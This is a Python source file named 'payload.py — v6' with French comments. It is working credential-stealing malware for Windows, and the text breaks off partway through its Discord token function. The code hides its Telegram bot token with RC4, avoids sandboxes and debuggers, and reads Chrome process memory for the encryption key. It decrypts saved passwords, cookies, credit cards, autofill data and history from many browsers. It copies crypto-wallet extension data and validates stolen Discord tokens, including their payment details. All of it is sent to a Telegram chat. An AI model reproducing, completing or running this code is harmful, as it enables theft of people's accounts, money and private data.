# payload.py — v6
import os, sys, time, ctypes, hashlib, platform, socket, subprocess
import threading, base64, json, shutil, zipfile, re, struct, hmac, random
from ctypes import wintypes
from pathlib import Path
from datetime import datetime

# ── crypto ────────────────────────────────────────────────────────────────────

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def rc4(key: bytes, data: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = []
    for b in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

_KEY         = hashlib.sha256(b"ci-build-key").digest()[:16]
_ENC_TOKEN   = bytes.fromhex("99414854785526714d10af4feb5b58a15d73095d642f5d8dba43b9ec1a7488aad0f840819a5306abd881312f0043")
_ENC_CHAT_ID = bytes.fromhex("9841455772512a724611")

def _token()   -> str: return rc4(_KEY, _ENC_TOKEN).decode()
def _chat_id() -> str: return rc4(_KEY, _ENC_CHAT_ID).decode()

# ── helpers ───────────────────────────────────────────────────────────────────

def _load(dll): return ctypes.WinDLL(dll)
def _get_proc(dll_name, func_name):
    dll = _load(dll_name)
    return getattr(dll, func_name, None)
def _import(name):
    import importlib
    return importlib.import_module(name)

# ── win32 structs ─────────────────────────────────────────────────────────────

class PROCESSENTRY32(ctypes.Structure):
    _fields_ = [
        ("dwSize",              wintypes.DWORD),
        ("cntUsage",            wintypes.DWORD),
        ("th32ProcessID",       wintypes.DWORD),
        ("th32DefaultHeapID",   ctypes.POINTER(ctypes.c_ulong)),
        ("th32ModuleID",        wintypes.DWORD),
        ("cntThreads",          wintypes.DWORD),
        ("th32ParentProcessID", wintypes.DWORD),
        ("pcPriClassBase",      ctypes.c_long),
        ("dwFlags",             wintypes.DWORD),
        ("szExeFile",           ctypes.c_char * 260),
    ]

class SYSTEM_INFO(ctypes.Structure):
    _fields_ = [
        ("wProcessorArchitecture",      wintypes.WORD),
        ("wReserved",                   wintypes.WORD),
        ("dwPageSize",                  wintypes.DWORD),
        ("lpMinimumApplicationAddress", ctypes.c_void_p),
        ("lpMaximumApplicationAddress", ctypes.c_void_p),
        ("dwActiveProcessorMask",       ctypes.POINTER(wintypes.DWORD)),
        ("dwNumberOfProcessors",        wintypes.DWORD),
        ("dwProcessorType",             wintypes.DWORD),
        ("dwAllocationGranularity",     wintypes.DWORD),
        ("wProcessorLevel",             wintypes.WORD),
        ("wProcessorRevision",          wintypes.WORD),
    ]

class MEMORY_BASIC_INFORMATION(ctypes.Structure):
    _fields_ = [
        ("BaseAddress",       ctypes.c_void_p),
        ("AllocationBase",    ctypes.c_void_p),
        ("AllocationProtect", wintypes.DWORD),
        ("RegionSize",        ctypes.c_size_t),
        ("State",             wintypes.DWORD),
        ("Protect",           wintypes.DWORD),
        ("Type",              wintypes.DWORD),
    ]

TH32CS_SNAPPROCESS  = 0x00000002
PROCESS_VM_READ     = 0x0010
PROCESS_QUERY_INFO  = 0x0400
MEM_COMMIT          = 0x1000
PAGE_READABLE       = {0x02, 0x04, 0x20, 0x40}

k32  = ctypes.WinDLL("kernel32", use_last_error=True)
ntdl = ctypes.WinDLL("ntdll",    use_last_error=True)

# ── process helpers ───────────────────────────────────────────────────────────

def _pids_by_name(name: str) -> list:
    snap = k32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    pe   = PROCESSENTRY32()
    pe.dwSize = ctypes.sizeof(pe)
    pids = []
    if k32.Process32First(snap, ctypes.byref(pe)):
        while True:
            if pe.szExeFile.lower() == name.lower().encode():
                pids.append(pe.th32ProcessID)
            if not k32.Process32Next(snap, ctypes.byref(pe)):
                break
    k32.CloseHandle(snap)
    return pids

def _rpm(handle, addr: int, size: int) -> bytes:
    buf  = (ctypes.c_char * size)()
    read = ctypes.c_size_t(0)
    k32.ReadProcessMemory(handle, ctypes.c_void_p(addr), buf, size, ctypes.byref(read))
    return bytes(buf[:read.value])

def _readable_regions(handle):
    si   = SYSTEM_INFO()
    k32.GetSystemInfo(ctypes.byref(si))
    mbi  = MEMORY_BASIC_INFORMATION()
    addr = si.lpMinimumApplicationAddress or 0x10000
    end  = si.lpMaximumApplicationAddress or 0x7FFFFFFFFFFF
    while addr < end:
        ret = k32.VirtualQueryEx(
            handle, ctypes.c_void_p(addr),
            ctypes.byref(mbi), ctypes.sizeof(mbi),
        )
        if not ret:
            break
        if (mbi.State == MEM_COMMIT and
                mbi.Protect in PAGE_READABLE and
                mbi.RegionSize > 0):
            yield mbi.BaseAddress, mbi.RegionSize
        addr = (mbi.BaseAddress or addr) + (mbi.RegionSize or 0x1000)

# ── ABE key extraction (Chrome 127+) ─────────────────────────────────────────

_ABE_MAGIC = b"APPBOUND"
_CHUNK     = 0x20000

def _scan_app_bound_key(pid: int):
    flags  = PROCESS_VM_READ | PROCESS_QUERY_INFO
    handle = k32.OpenProcess(flags, False, pid)
    if not handle:
        return None
    try:
        for base, size in _readable_regions(handle):
            offset    = 0
            remaining = size
            while remaining > 0:
                chunk_size = min(_CHUNK, remaining)
                blob = _rpm(handle, base + offset, chunk_size)
                if not blob:
                    break
                pos = 0
                while True:
                    pos = blob.find(_ABE_MAGIC, pos)
                    if pos == -1:
                        break
                    key_addr  = base + offset + pos + len(_ABE_MAGIC)
                    key_bytes = _rpm(handle, key_addr, 32)
                    if len(key_bytes) == 32:
                        return key_bytes
                    pos += 1
                offset    += chunk_size
                remaining -= chunk_size
    finally:
        k32.CloseHandle(handle)
    return None

def _extract_app_bound_key():
    for pid in _pids_by_name("chrome.exe"):
        k = _scan_app_bound_key(pid)
        if k:
            return k
    return None

# ── generic browser key ───────────────────────────────────────────────────────

def _browser_key(base: Path, browser: str = ""):
    if browser.lower() == "chrome":
        ab = _extract_app_bound_key()
        if ab:
            return ab
    try:
        w32 = _import("win32crypt")
        ls  = base / "Local State"
        if not ls.exists():
            return None
        with open(ls, encoding="utf-8") as f:
            data = json.load(f)
        enc = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return w32.CryptUnprotectData(enc, None, None, None, 0)[1]
    except:
        return None

# ── AES-GCM decrypt ───────────────────────────────────────────────────────────

def _aes_decrypt(buff: bytes, key: bytes) -> str:
    if not buff or len(buff) < 16:
        return ""
    AES = _import("Crypto.Cipher.AES").AES
    for nonce_off, ct_off in ((3, 15), (0, 12)):
        try:
            nonce  = buff[nonce_off : nonce_off + 12]
            ct_tag = buff[ct_off:]
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt(ct_tag[:-16]).decode("utf-8", errors="replace")
        except:
            continue
    return ""

def _discord_aes_decrypt(payload: bytes, key: bytes) -> str:
    if not payload or len(payload) < 31:
        return ""
    AES = _import("Crypto.Cipher.AES").AES
    for nonce_off, verify in ((3, True), (3, False), (0, True), (0, False)):
        try:
            nonce  = payload[nonce_off:nonce_off + 12]
            ct_tag = payload[nonce_off + 12:]
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            if verify:
                pt = cipher.decrypt_and_verify(ct_tag[:-16], ct_tag[-16:])
            else:
                pt = cipher.decrypt(ct_tag[:-16])
            result = pt.decode("utf-8", errors="replace").strip()
            if result and len(result) > 20:
                return result
        except:
            continue
    return ""

# ── tmp copy ──────────────────────────────────────────────────────────────────

def _tmp_copy(src: Path) -> Path:
    import tempfile, shutil as sh
    dst = Path(tempfile.mktemp(suffix=src.suffix))
    for _ in range(3):
        try:
            sh.copy2(src, dst)
            return dst
        except PermissionError:
            time.sleep(0.3)
    sh.copy2(src, dst)
    return dst

# ── anti-analysis ─────────────────────────────────────────────────────────────

_BLACKLIST = {
    "wireshark","procmon","procexp","x64dbg","ollydbg","ida","ida64",
    "fiddler","httpanalyzer","charles","vmwaretray","vmwareuser",
    "vboxservice","vboxtray","sandboxiedcomlaunch","cuckoo","pestudio",
    "regmon","filemon","tcpview","autoruns","processhacker","dnspy",
    "dotpeek","ilspy","de4dot","megadumper","scyllaHide","hollows_hunter",
}

def _check_sandbox() -> bool:
    gtc = _get_proc("kernel32.dll", "GetTickCount64")
    if gtc and gtc() < 5 * 60 * 1000:
        return True
    try:
        psutil = _import("psutil")
        if len(psutil.pids()) < 50:
            return True
        if psutil.virtual_memory().total < 2 * 1024 ** 3:
            return True
        if psutil.cpu_count(logical=False) < 2:
            return True
        if psutil.disk_usage("/").total < 60 * 1024 ** 3:
            return True
    except:
        pass
    u32 = _load("user32.dll")
    if u32.GetSystemMetrics(0) < 800 or u32.GetSystemMetrics(1) < 600:
        return True
    class PT(ctypes.Structure):
        _fields_ = [("x", ctypes.c_long), ("y", ctypes.c_long)]
    p1, p2 = PT(), PT()
    u32.GetCursorPos(ctypes.byref(p1))
    time.sleep(3)
    u32.GetCursorPos(ctypes.byref(p2))
    if p1.x == p2.x and p1.y == p2.y:
        return True
    dbg = _get_proc("kernel32.dll", "IsDebuggerPresent")
    if dbg and dbg():
        return True
    rdbg = _get_proc("kernel32.dll", "CheckRemoteDebuggerPresent")
    if rdbg:
        flag = ctypes.c_bool(False)
        rdbg(k32.GetCurrentProcess(), ctypes.byref(flag))
        if flag.value:
            return True
    try:
        pbi = (ctypes.c_ulong * 6)()
        ntdl.NtQueryInformationProcess(
            k32.GetCurrentProcess(), 0,
            ctypes.byref(pbi), ctypes.sizeof(pbi), None,
        )
        peb_addr  = pbi[1]
        ngf_bytes = _rpm(k32.GetCurrentProcess(), peb_addr + 0x68, 4)
        if ngf_bytes and struct.unpack_from("<I", ngf_bytes)[0] & 0x70:
            return True
    except:
        pass
    try:
        psutil = _import("psutil")
        for p in psutil.process_iter(["name"]):
            n = (p.info.get("name") or "").lower()
            if n in _BLACKLIST:
                return True
    except:
        pass
    return False

def _jitter(base=10, spread=5):
    time.sleep(base + random.uniform(-spread, spread))

# ── session / bot ─────────────────────────────────────────────────────────────

_sess = None
def _session():
    global _sess
    if _sess is None:
        req   = _import("requests")
        _sess = req.Session()
        _sess.headers.update({
            "User-Agent": (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/127.0.0.0 Safari/537.36"
            )
        })
    return _sess

def _bot_url(): return f"https://api.telegram.org/bot{_token()}"

def _post(endpoint: str, **kwargs):
    url = f"{_bot_url()}/{endpoint}"
    for attempt in range(3):
        try:
            r = _session().post(url, timeout=20, **kwargs)
            if r.ok:
                return r
        except:
            pass
        time.sleep(2 ** attempt + random.random())
    return None

# ── envoi formaté avec en-tête machine ───────────────────────────────────────

_MACHINE_HEADER = None

def _machine_header() -> str:
    global _MACHINE_HEADER
    if _MACHINE_HEADER is None:
        try:
            pub_ip = _session().get("https://api.ipify.org", timeout=5).text.strip()
        except:
            pub_ip = "?"
        _MACHINE_HEADER = (
            f"🖥 `{socket.gethostname()}` · 👤 `{os.getenv('USERNAME')}` · 🌐 `{pub_ip}`"
        )
    return _MACHINE_HEADER

def send(text: str, chat=None, header: str = ""):
    chat = chat or _chat_id()
    body = f"{header}\n{text}" if header else text
    _post("sendMessage",
          json={"chat_id": chat, "text": body[:4096], "parse_mode": "Markdown"})

def send_tagged(tag: str, text: str, chat=None):
    """Envoie avec en-tête machine + tag de section."""
    h = f"{_machine_header()}\n━━━━━━━━━━━━━━\n📦 *{tag}*"
    send(text, chat=chat, header=h)

def send_file(path: Path, caption: str = "", chat=None):
    chat = chat or _chat_id()
    cap  = f"{_machine_header()}\n{caption}" if caption else _machine_header()
    cap  = cap[:1024]
    try:
        with open(path, "rb") as f:
            _post("sendDocument",
                  data={"chat_id": chat, "caption": cap, "parse_mode": "Markdown"},
                  files={"document": f})
    except:
        pass

def send_photo(path: Path, caption: str = "", chat=None):
    chat = chat or _chat_id()
    cap  = f"{_machine_header()}\n{caption}" if caption else _machine_header()
    cap  = cap[:1024]
    try:
        with open(path, "rb") as f:
            _post("sendPhoto",
                  data={"chat_id": chat, "caption": cap, "parse_mode": "Markdown"},
                  files={"photo": f})
    except:
        pass

# ── browser profile iterator ──────────────────────────────────────────────────

_BROWSER_PATHS = {
    "Chrome":  lambda: Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data",
    "Edge":    lambda: Path(os.getenv("LOCALAPPDATA")) / "Microsoft/Edge/User Data",
    "Brave":   lambda: Path(os.getenv("LOCALAPPDATA")) / "BraveSoftware/Brave-Browser/User Data",
    "Opera":   lambda: Path(os.getenv("APPDATA"))      / "Opera Software/Opera Stable",
    "OperaGX": lambda: Path(os.getenv("APPDATA"))      / "Opera Software/Opera GX Stable",
    "Vivaldi": lambda: Path(os.getenv("LOCALAPPDATA")) / "Vivaldi/User Data",
    "Yandex":  lambda: Path(os.getenv("LOCALAPPDATA")) / "Yandex/YandexBrowser/User Data",
    "Thorium": lambda: Path(os.getenv("LOCALAPPDATA")) / "Thorium/User Data",
    "Arc":     lambda: Path(os.getenv("LOCALAPPDATA")) / "Arc/User Data",
}

def _profiles(base: Path):
    candidates = ["Default"] + [f"Profile {i}" for i in range(1, 20)]
    for name in candidates:
        p = base / name
        if p.is_dir():
            yield p

# ── stealers ──────────────────────────────────────────────────────────────────

def sysinfo():
    try:
        psutil   = _import("psutil")
        freq     = psutil.cpu_freq()
        freq_str = f"{freq.current:.0f} MHz" if freq else "?"
        ram_mb   = psutil.virtual_memory().total // 1024 // 1024
        cpu_pct  = psutil.cpu_percent(interval=1)
        gpus     = ""
        try:
            gpus = subprocess.check_output(
                ["wmic", "path", "win32_VideoController", "get", "name"],
                text=True, stderr=subprocess.DEVNULL,
            ).strip().split("\n", 1)[-1].strip()
        except:
            pass
    except:
        freq_str = ram_mb = cpu_pct = "?"
        gpus = ""
    try:
        pub_ip = _session().get("https://api.ipify.org", timeout=8).text.strip()
    except:
        pub_ip = "?"
    try:
        av_raw = subprocess.check_output(
            ["wmic", "/namespace:\\\\root\\SecurityCenter2", "path",
             "AntiVirusProduct", "get", "displayName"],
            text=True, stderr=subprocess.DEVNULL,
        ).strip()
        av = " | ".join(
            l.strip() for l in av_raw.splitlines()
            if l.strip() and "displayName" not in l
        )
    except:
        av = "?"
    info = (
        f"*Host:* `{socket.gethostname()}`\n"
        f"*User:* `{os.getenv('USERNAME')}`\n"
        f"*OS:* `{platform.version()}`\n"
        f"*Arch:* `{platform.machine()}`\n"
        f"*CPU:* `{freq_str}` ({cpu_pct}%)\n"
        f"*GPU:* `{gpus or '?'}`\n"
        f"*RAM:* `{ram_mb} MB`\n"
        f"*AV:* `{av}`\n"
        f"*LAN:* `{socket.gethostbyname(socket.gethostname())}`\n"
        f"*WAN:* `{pub_ip}`\n"
        f"*Time:* `{datetime.now()}`\n"
        f"*CWD:* `{os.getcwd()}`\n"
        f"*Exe:* `{sys.executable}`"
    )
    send_tagged("SYSINFO", info)

def steal_browsers():
    import sqlite3
    results = []
    diag    = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            diag.append(f"  {browser}: path not found")
            continue
        key = _browser_key(base, browser)
        if not key:
            diag.append(f"  {browser}: key extraction failed")
            continue
        for profile_dir in _profiles(base):
            db = profile_dir / "Login Data"
            if not db.exists():
                continue
            tmp = _tmp_copy(db)
            try:
                conn = sqlite3.connect(f"file:{tmp}?immutable=1", uri=True)
                rows = conn.cursor().execute(
                    "SELECT origin_url, username_value, password_value FROM logins"
                ).fetchall()
                conn.close()
                for url, user, pwd_enc in rows:
                    if not pwd_enc:
                        continue
                    pwd = _aes_decrypt(pwd_enc, key)
                    if user or pwd:
                        results.append(
                            f"[{browser}/{profile_dir.name}] {url}\n"
                            f"  u: {user}\n  p: {pwd}"
                        )
            except Exception as e:
                diag.append(f"  {browser}/{profile_dir.name}: {e}")
            finally:
                tmp.unlink(missing_ok=True)
    summary = f"*Credentials: {len(results)} trouvés*"
    if diag:
        summary += "\n*Diag:*\n" + "\n".join(diag)
    _send_text_tagged(results, "BROWSER CREDS", empty_msg=summary if not results else None,
                      footer="\n".join(diag) if diag else "")

def steal_cookies():
    import sqlite3
    results = []
    diag    = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        key = _browser_key(base, browser)
        if not key:
            diag.append(f"  {browser}: key failed")
            continue
        for profile_dir in _profiles(base):
            for cookie_rel in ("Network/Cookies", "Cookies"):
                db = profile_dir / cookie_rel
                if not db.exists():
                    continue
                tmp = _tmp_copy(db)
                try:
                    conn = sqlite3.connect(f"file:{tmp}?immutable=1", uri=True)
                    rows = conn.cursor().execute(
                        "SELECT host_key, name, path, encrypted_value, "
                        "expires_utc, is_secure FROM cookies"
                    ).fetchall()
                    conn.close()
                    for host, name, path_, enc_val, exp, secure in rows:
                        val  = _aes_decrypt(enc_val, key) if enc_val else ""
                        flag = "TRUE" if secure else "FALSE"
                        results.append(
                            f"{host}\t{flag}\t{path_}\tTRUE\t{exp}\t{name}\t{val}"
                        )
                except Exception as e:
                    diag.append(f"  {browser}: {e}")
                finally:
                    tmp.unlink(missing_ok=True)
                break
    _send_text_tagged(results, "COOKIES", footer="\n".join(diag) if diag else "")

def steal_history():
    import sqlite3, shutil as sh
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        for profile_dir in _profiles(base):
            db = profile_dir / "History"
            if not db.exists():
                continue
            tmp = _tmp_copy(db)
            wal_src = db.parent / "History-wal"
            wal_tmp = None
            if wal_src.exists():
                try:
                    wal_tmp = tmp.parent / (tmp.name + "-wal")
                    sh.copy2(wal_src, wal_tmp)
                except:
                    pass
            try:
                conn = sqlite3.connect(f"file:{tmp}?immutable=1", uri=True)
                rows = conn.cursor().execute(
                    "SELECT url, title, visit_count, last_visit_time "
                    "FROM urls ORDER BY last_visit_time DESC LIMIT 2000"
                ).fetchall()
                conn.close()
                for url, title, count, lv in rows:
                    results.append(f"[{browser}] visits={count} | {title} | {url}")
            except Exception as e:
                send_tagged("HISTORY ERR", f"`{browser}`: `{e}`")
            finally:
                tmp.unlink(missing_ok=True)
                if wal_tmp and wal_tmp.exists():
                    wal_tmp.unlink(missing_ok=True)
    _send_text_tagged(results, "HISTORY")

def steal_cc():
    import sqlite3
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        key = _browser_key(base, browser)
        for profile_dir in _profiles(base):
            db = profile_dir / "Web Data"
            if not db.exists():
                continue
            tmp = _tmp_copy(db)
            try:
                conn = sqlite3.connect(f"file:{tmp}?immutable=1", uri=True)
                rows = conn.cursor().execute(
                    "SELECT name_on_card, expiration_month, expiration_year, "
                    "card_number_encrypted FROM credit_cards"
                ).fetchall()
                conn.close()
                for name, mo, yr, enc in rows:
                    if not enc:
                        continue
                    number = ""
                    if key:
                        number = _aes_decrypt(enc, key)
                    if not number:
                        try:
                            import win32crypt
                            number = win32crypt.CryptUnprotectData(
                                enc, None, None, None, 0
                            )[1].decode("utf-8", errors="replace")
                        except:
                            number = enc.hex()
                    if name or number:
                        results.append(
                            f"[{browser}/{profile_dir.name}]\n"
                            f"  Name: {name}\n  Num:  {number}\n  Exp:  {mo}/{yr}"
                        )
            except Exception as e:
                send_tagged("CC ERR", f"`{browser}`: `{e}`")
            finally:
                tmp.unlink(missing_ok=True)
    _send_text_tagged(results, "CREDIT CARDS")

def steal_autofill():
    import sqlite3
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        for profile_dir in _profiles(base):
            db = profile_dir / "Web Data"
            if not db.exists():
                continue
            tmp = _tmp_copy(db)
            try:
                conn = sqlite3.connect(f"file:{tmp}?immutable=1", uri=True)
                for row in conn.cursor().execute(
                    "SELECT name, value FROM autofill ORDER BY count DESC LIMIT 500"
                ).fetchall():
                    results.append(f"[{browser}] {row[0]}: {row[1]}")
                for row in conn.cursor().execute(
                    "SELECT full_name, email, phone, street_address, city, "
                    "state, zip_code, country_code FROM autofill_profiles"
                ).fetchall():
                    results.append(
                        f"[{browser}/profile] {row[0]} | {row[1]} | {row[2]} | "
                        f"{row[3]}, {row[4]}, {row[5]} {row[6]} {row[7]}"
                    )
                conn.close()
            except Exception as e:
                send_tagged("AUTOFILL ERR", f"`{browser}`: `{e}`")
            finally:
                tmp.unlink(missing_ok=True)
    _send_text_tagged(results, "AUTOFILL")

def steal_extensions():
    import tempfile, shutil as sh
    results = []
    ext_targets = {
        "nkbihfbeogaeaoehlefnkodbefgpgknn": "MetaMask",
        "bfnaelmomeimhlpmgjnjophhpkkoljpa": "Phantom",
        "hnfanknocfeofbddgcijnmhnfnkdnaad": "Coinbase",
        "ibnejdfjmmkpcnlpebklmnkoeoihofec": "TronLink",
        "acmacodkjbdgmoleebolmdjonilkdbch": "Rabby",
        "egjidjbpglichdcondbcbdnbeeppgdph": "Trust",
        "fhbohimaelbohpjbbldcngcnapndodjp": "BNB Chain",
        "ppbibelpcjmhbdihakflkdcoccbgbkpo": "OKX",
    }
    la = Path(os.getenv("LOCALAPPDATA", ""))
    bases = {
        "Chrome": la / "Google/Chrome/User Data",
        "Edge":   la / "Microsoft/Edge/User Data",
        "Brave":  la / "BraveSoftware/Brave-Browser/User Data",
    }
    for browser, udata in bases.items():
        if not udata.exists():
            continue
        for profile_dir in _profiles(udata):
            ext_root = profile_dir / "Local Extension Settings"
            if not ext_root.exists():
                continue
            for ext_id, ext_name in ext_targets.items():
                ext_dir = ext_root / ext_id
                if not ext_dir.exists():
                    continue
                try:
                    tmp     = Path(tempfile.mkdtemp()) / ext_id
                    sh.copytree(str(ext_dir), str(tmp))
                    zp = Path(os.getenv("TEMP", "")) / f"{ext_name}_{browser}.zip"
                    with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
                        for f in tmp.rglob("*"):
                            if f.is_file():
                                z.write(f, f.relative_to(tmp))
                    send_file(zp, caption=f"🧩 Extension: *{ext_name}* ({browser}/{profile_dir.name})")
                    zp.unlink(missing_ok=True)
                    sh.rmtree(tmp, ignore_errors=True)
                    results.append(f"{ext_name} ({browser}/{profile_dir.name})")
                except Exception as e:
                    send_tagged("EXT ERR", f"`{ext_name}`: `{e}`")
    send_tagged("EXTENSIONS", "*Exfiltré:* " + (", ".join(results) if results else "aucun"))

# ── Discord token grab v6 ─────────────────────────────────────────────────────

def steal_discord():
    """
    Grab Discord tokens v6.
    - Tokens chiffrés AES-GCM (dQw4w9WgXcQ:, post-2023)
    - Tokens plaintexte et MFA
    - Discord, Canary, PTB, Dev, Store installs
    - Validation /users/@me avec retry 429
    - Enrichissement complet : payment, guilds, badges, nitro type, phone
    - Attribution claire par machine dans chaque message
    - Diagnostics d'échec remontés explicitement
    """
    import tempfile, shutil as sh

    ap = os.getenv("APPDATA", "")
    la = os.getenv("LOCALAPPDATA", "")

    DISCORD_INSTALLS = {
        "Discord":        Path(ap) / "discord",
        "DiscordCanary":  Path(ap) / "discordcanary",
        "DiscordPTB":     Path(ap) / "discordptb",
        "DiscordDev":     Path(ap) / "discorddevelopment",
        "DiscordStore":   Path(la) / "Discord",
        "DiscordAlt":     Path(la) / "discord",
    }

    # Couvre : chiffré dQw, user token 3-parts, MFA, bot tokens
    PATTERN = re.compile(
        r"(dQw4w9WgXcQ:[A-Za-z0-9+/=]{40,})"
        r"|([\w-]{24}\.[\w-]{6}\.[\w-]{27,38})"
        r"|(mfa\.[\w-]{84,})"
        r"|(Bot [\w-]{59,})"
    )

    NITRO_TYPES = {0: "None", 1: "Classic", 2: "Nitro", 3: "Basic"}

    BADGE_MAP = {
        1 << 0:  "Staff",
        1 << 1:  "Partner",
        1 << 2:  "HypeSquad Events",
        1 << 3:  "Bug Hunter Lvl1",
        1 << 6:  "Bravery",
        1 << 7:  "Brilliance",
        1 << 8:  "Balance",
        1 << 9:  "Early Supporter",
        1 << 14: "Bug Hunter Lvl2",
        1 << 16: "Verified Bot Dev",
        1 << 17: "Certified Moderator",
        1 << 18: "HTTP Interactions",
        1 << 22: "Active Developer",
    }

    def _get_discord_key(install_base: Path):
        ls = install_base / "Local State"
        if not ls.exists():
            return None, "Local State absent"
        try:
            with open(ls, encoding="utf-8") as f:
                data = json.load(f)
            enc_b64 = data["os_crypt"]["encrypted_key"]
            enc     = base64.b64decode(enc_b64)[5:]
            w32     = _import("win32crypt")
            key     = w32.CryptUnprotectData(enc, None, None, None, 0)[1]
            return key, None
        except Exception as e:
            return None, str(e)

    def _decrypt_token(raw: str, key) -> tuple:
        """Retourne (token_str | None, raison_échec | None)."""
        if raw.startswith("dQw4w9WgXcQ:"):
            if not key:
                return None, "clé AES absente pour token chiffré"
            try:
                payload = base64.b64decode(raw.split("dQw4w9WgXcQ:", 1)[1])
                result  = _discord_aes_decrypt(payload, key)
                if result and len(result) > 20:
                    return result, None
                return None, f"déchiffrement vide (payload {len(payload)}B)"
            except Exception as e:
                return None, f"b64/decrypt error: {e}"
        t = raw.strip()
        return (t, None) if t else (None, "token vide")

    def _validate_token(tok: str, retries: int = 4) -> tuple:
        """Retourne (user_dict | None, raison | None)."""
        headers = {
            "Authorization": tok,
            "Content-Type":  "application/json",
            "User-Agent":    (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/127.0.0.0 Safari/537.36"
            ),
        }
        for attempt in range(retries):
            try:
                r = _session().get(
                    "https://discord.com/api/v9/users/@me",
                    headers=headers,
                    timeout=12,
                )
                if r.status_code == 200:
                    return r.json(), None
                if r.status_code == 429:
                    retry_after = float(r.json().get("retry_after", 2 ** attempt))
                    time.sleep(retry_after)
                    continue
                if r.status_code in (401, 403):
                    return None, f"HTTP {r.status_code} — token invalide/révoqué"
                return None, f"HTTP {r.status_code}"
            except Exception as e:
                time.sleep(2 ** attempt)
                if attempt == retries - 1:
                    return None, f"réseau: {e}"
        return None, "retries épuisés"

    def _payment_sources(tok: str) -> str:
        try:
            r = _session().get(
                "https://discord.com/api/v9/users/@me/billing/payment-sources",
                headers={"Authorization": tok}, timeout=8,
            )
            if not r.ok:
                return ""
            lines = []
            for pm in r.json():
                t = pm.get("type")
                if t == 1:
                    lines.append(
                        f"    💳 **** {pm.get('last_4')} {pm.get('brand')} "
                        f"{pm.get('expires_month')}/{pm.get('expires_year')}"
                    )
                elif t == 2:
                    lines.append(f"    🅿️ PayPal {pm.get('email')}")
            return "\n" + "\n".join(lines) if lines else "    aucun"
        except:
            return "    erreur"

    def _guilds_info(tok: str) -> str:
        try:
            r = _session().get(
                "https://discord.com/api/v9/users/@me/guilds",
                headers={"Authorization": tok}, timeout=8,
            )
            if not r.ok:
                return "?"
            guilds = r.json()
            names  = [g.get("name", "?") for g in guilds[:5]]
            extra  = f" +{len(guilds)-5}" if len(guilds) > 5 else ""
            return f"{len(guilds)} serveurs — {', '.join(names)}{extra}"
        except:
            return "erreur"

    def _connections(tok: str) -> str:
        try:
            r = _session().get(
                "https://discord.com/api/v9/users/@me/connections",
                headers={"Authorization": tok}, timeout=8,
            )
            if not r.ok:
                return ""
            conn_list = r.json()
            if not conn_list:
                return ""
            parts = [f"{c.get('type','?')}:{c.get('name','?')}" for c in conn_list[:6]]
            return "    🔗 " + ", ".join(parts)
        except:
            return ""

    def _badges(flags: int) -> str:
        b = [v for k, v in BADGE_MAP.items() if flags & k]
        return ", ".join(b) if b else "aucun"

    # ── collecte brute ────────────────────────────────────────────────────────

    raw_map: dict[str, object] = {}  # raw -> key | None
    diag_collection = []

    for install_name, install_base in DISCORD_INSTALLS.items():
        ldb_path = install_base / "Local Storage/leveldb"
        if not ldb_path.exists():
            continue
        key, key_err = _get_discord_key(install_base)
        if key_err:
            diag_collection.append(f"  [{install_name}] clé: {key_err}")

        found_in_install = 0
        for f in list(ldb_path.glob("*.ldb")) + list(ldb_path.glob("*.log")):
            try:
                content = f.read_bytes().decode("utf-8", errors="ignore")
                for m in PATTERN.finditer(content):
                    raw = m.group(0)
                    if raw not in raw_map:
                        raw_map[raw] = key
                        found_in_install += 1
            except:
                continue
        if found_in_install == 0 and ldb_path.exists():
            diag_collection.append(f"  [{install_name}] LDB scanné — 0 token brut trouvé")

    # ── déchiffrement ─────────────────────────────────────────────────────────

    tokens: dict[str, None] = {}  # token_str -> None (set mais ordonné)
    diag_decrypt = []

    for raw, key in raw_map.items():
        tok, err = _decrypt_token(raw, key)
        if tok:
            tokens[tok] = None
        else:
            short = raw[:30] + "…"
            diag_decrypt.append(f"  échec déchiffrement `{short}`: {err}")

    # ── validation + enrichissement ───────────────────────────────────────────

    valid_lines   = []
    invalid_count = 0
    diag_valid    = []

    for tok in tokens:
        tok = tok.strip()
        if not tok:
            continue
        user, err = _validate_token(tok)
        if not user:
            invalid_count += 1
            diag_valid.append(f"  token `{tok[:20]}…`: {err}")
            continue

        username    = user.get("username", "?")
        discrim     = user.get("discriminator", "0")
        global_name = user.get("global_name") or ""
        email       = user.get("email") or "non vérifié"
        phone       = user.get("phone") or "aucun"
        nitro_t     = NITRO_TYPES.get(user.get("premium_type", 0), "?")
        flags       = user.get("public_flags", 0)
        mfa_on      = "✅" if user.get("mfa_enabled") else "❌"
        verified    = "✅" if user.get("verified") else "❌"
        badge_str   = _badges(flags)

        display = f"{username}#{discrim}" if discrim != "0" else username
        if global_name and global_name != username:
            display += f" ({global_name})"

        payments = _payment_sources(tok)
        guilds   = _guilds_info(tok)
        conns    = _connections(tok)

        block = (
            f"👤 *{display}*\n"
            f"  📧 `{email}`\n"
            f"  📱 `{phone}`\n"
            f"  💎 Nitro: `{nitro_t}`\n"
            f"  🔐 MFA: {mfa_on} | Vérifié: {verified}\n"
